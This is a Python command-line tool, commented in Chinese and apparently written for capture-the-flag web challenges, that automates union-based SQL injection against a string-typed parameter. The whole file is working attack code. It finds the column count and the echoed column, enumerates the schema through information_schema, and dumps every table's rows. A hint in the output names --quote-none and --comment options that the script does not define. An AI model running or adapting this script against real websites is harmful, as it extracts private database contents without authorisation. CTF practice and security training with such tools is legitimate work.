#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
web_sqli_union.py —— 字符型 SQLi 的 union 数据通道

归约
----
万能密码只让 WHERE 恒真，回显的是「第一行记录」，不是 flag。
当 flag 存在别的库/表/行里，需要的是**一条把任意查询结果送进回显位的数据通道**：
    '<闭合> union select <列1,...,列N>#   →  把第 k 列换成任意子查询
所以动作顺序固定：定列数 → 定回显位 → 爆库表列 → 逐表取数据。

已验证陷阱（务必保留）
----------------------
定回显位时若把裸标记 CTFMARK77 放进某列，MySQL 会把它当**列名**，
报错信息里回显该字符串 → 误判成「这一列是回显位」。
正确做法：用 hex 字面量 0x4354464d41524b3737，并同时要求响应不含 SQL 报错。

用法
----
  python web_sqli_union.py --url http://T/check.php --param username --extra password=x
  python web_sqli_union.py --url http://T/check.php --probe-only        # 只定列数/回显位
  python web_sqli_union.py --url http://T/check.php --expr "version()"  # 自定义表达式
  python web_sqli_union.py --url http://T/check.php --dump-table l0ve1ysq1
"""
import argparse
import os
import re
import sys
import urllib.parse
import urllib.request

# 不收 Syc{...}：源码注释里的诱饵 flag 常是这个前缀，收了会因「结果偏见」提前误停
FLAG_RE = re.compile(
    r"(CTF2\{[^}]*\}|DASCTF\{[^}]*\}|flag\{[^}]*\}|FLAG\{[^}]*\})", re.I)
ERR_RE = re.compile(
    r"SQL syntax|Unknown column|Operand should contain|different number of columns|near '|doesn't exist",
    re.I)
MARK = "0x4354464d41524b3737"  # 'CTFMARK77' 的 hex：不会被当列名


def req(url, param, value, method, extra, timeout):
    d = dict(extra or {})
    d[param] = value
    body = None
    if method.upper() == "GET":
        full = url + ("&" if "?" in url else "?") + urllib.parse.urlencode(d)
    else:
        full = url
        body = urllib.parse.urlencode(d).encode()
    r = urllib.request.Request(full, data=body, headers={"User-Agent": "ctf-tool/1.0"})
    with urllib.request.urlopen(r, timeout=timeout) as f:
        return f.read().decode("utf-8", "replace")


def flat(t):
    return re.sub(r"\s+", " ", re.sub(r"<[^>]+>", " ", t)).strip()


def is_err(t):
    return bool(ERR_RE.search(t))


def find_flag(t):
    m = FLAG_RE.search(t)
    return m.group(1) if m else None


def hit(t):
    """命中即打印并退出（沿用工具层约定）。"""
    f = find_flag(t)
    if f:
        print("\n=== FLAG ===\n%s" % f)
        sys.stdout.flush()
        os._exit(0)
    return f


def main():
    a = build_args()
    print("[*] 1) 基线 + 单引号探针（报错即语句形状图）")
    base = req(a.url, a.param, "admin", a.method, a.extra, a.timeout)
    probe = req(a.url, a.param, "admin'", a.method, a.extra, a.timeout)
    print("    基线 size=%d | 单引号含 SQL 报错=%s" % (len(base), is_err(probe)))

    print("[*] 2) 定列数（union select 1..N，首个不报错者）")
    n = None
    for i in range(1, a.max_cols + 1):
        cols = ",".join(str(k) for k in range(1, i + 1))
        t = req(a.url, a.param, "' union select %s#" % cols, a.method, a.extra, a.timeout)
        if not is_err(t):
            n = i
            print("    列数 = %d | 回显样本: %s" % (i, flat(t)[-140:]))
            hit(t)
            break
    if n is None:
        print("[!] 未定出列数；试 --quote-none 或改 --comment")
        return 1

    print("[*] 3) 定回显位（hex 字面量 + 排除报错回显，避免误判）")
    markers = []
    for k in range(1, n + 1):
        cols = ["0"] * n
        cols[k - 1] = MARK
        t = req(a.url, a.param, "' union select %s#" % ",".join(cols),
                a.method, a.extra, a.timeout)
        if "CTFMARK77" in t and not is_err(t):
            markers.append(k)
    if not markers:
        print("[!] 无回显位；可能结果被页面过滤")
        return 1
    pos = markers[0]
    print("    回显位 = %s（全部: %s）" % (pos, markers))

    def run(expr, label):
        cols = ["0"] * n
        cols[pos - 1] = expr
        t = req(a.url, a.param, "' union select %s#" % ",".join(cols),
                a.method, a.extra, a.timeout)
        print("    [%s] %s" % (label, flat(t)[-200:]))
        hit(t)
        return t

    if a.probe_only:
        print("[*] --probe-only：停在形状探测")
        return 0
    if a.expr:
        run(a.expr, "expr")
        return 1

    print("[*] 4) 库 / 表 / 列")
    run("database()", "db")
    t = run("(select group_concat(table_name) from information_schema.tables "
            "where table_schema=database())", "tables")
    # group_concat 输出是「逗号分隔、无空格」的连续段；用形状取，别把页面文字混进来
    m = re.search(r"([A-Za-z_][A-Za-z0-9_]*(?:,[A-Za-z_][A-Za-z0-9_]*)+)", flat(t))
    tables = m.group(1).split(",") if m else []
    if not tables:  # 单表时回退：取回显位里最长的类表名 token
        cand = [x for x in re.findall(r"[A-Za-z_][A-Za-z0-9_]{2,}", flat(t))
                if x.lower() not in ("check", "syclover", "cl4y", "login", "success",
                                     "hello", "your", "password", "array", "string")]
        tables = cand[:3]

    print("[*] 5) 逐表取数据")
    todo = ([x.strip() for x in a.tables.split(",")] if a.tables
            else ([a.dump_table] if a.dump_table else tables))
    for tb in todo:
        tb = tb.strip("`', ")
        if not tb:
            continue
        hexname = "0x" + tb.encode().hex()
        t2 = run("(select group_concat(column_name) from information_schema.columns "
                 "where table_schema=database() and table_name=%s)" % hexname,
                 "cols:" + tb)
        m2 = re.search(r"([A-Za-z_][A-Za-z0-9_]*(?:,[A-Za-z_][A-Za-z0-9_]*)+)", flat(t2))
        if m2:
            cnames = list(dict.fromkeys(m2.group(1).split(",")))
        else:  # 单列表回退
            cand = [x for x in re.findall(r"[A-Za-z_][A-Za-z0-9_]{2,}", flat(t2))
                    if x.lower() not in ("check", "cols", "login", "success", "hello",
                                         "your", "password", "array", "string")]
            cnames = cand[:1]
        if not cnames:
            continue
        expr = "(select group_concat(concat_ws(0x7c,%s)) from `%s`)" % (
            ",".join("`%s`" % c for c in cnames), tb)
        run(expr, "dump:" + tb)
    print("[!] 未直接命中 flag 格式；上方回显可能含需人工拼接的片段")
    return 1


def build_args():
    p = argparse.ArgumentParser(description="字符型 SQLi 的 union 数据通道")
    p.add_argument("--url", required=True, help="注入点 URL（如 check.php）")
    p.add_argument("--param", default="username")
    p.add_argument("--extra", nargs="*", default=[], help="附加参数 k=v")
    p.add_argument("--method", default="GET", choices=["GET", "POST"])
    p.add_argument("--timeout", type=int, default=15)
    p.add_argument("--max-cols", type=int, default=8)
    p.add_argument("--probe-only", action="store_true")
    p.add_argument("--expr", help="只跑一个自定义表达式（放在回显位）")
    p.add_argument("--dump-table", help="只 dump 指定表")
    p.add_argument("--tables", help="手动给表名列表（逗号分隔），跳过自动解析")
    a = p.parse_args()
    a.extra = dict(x.split("=", 1) for x in a.extra if "=" in x)
    return a


if __name__ == "__main__":
    sys.exit(main())
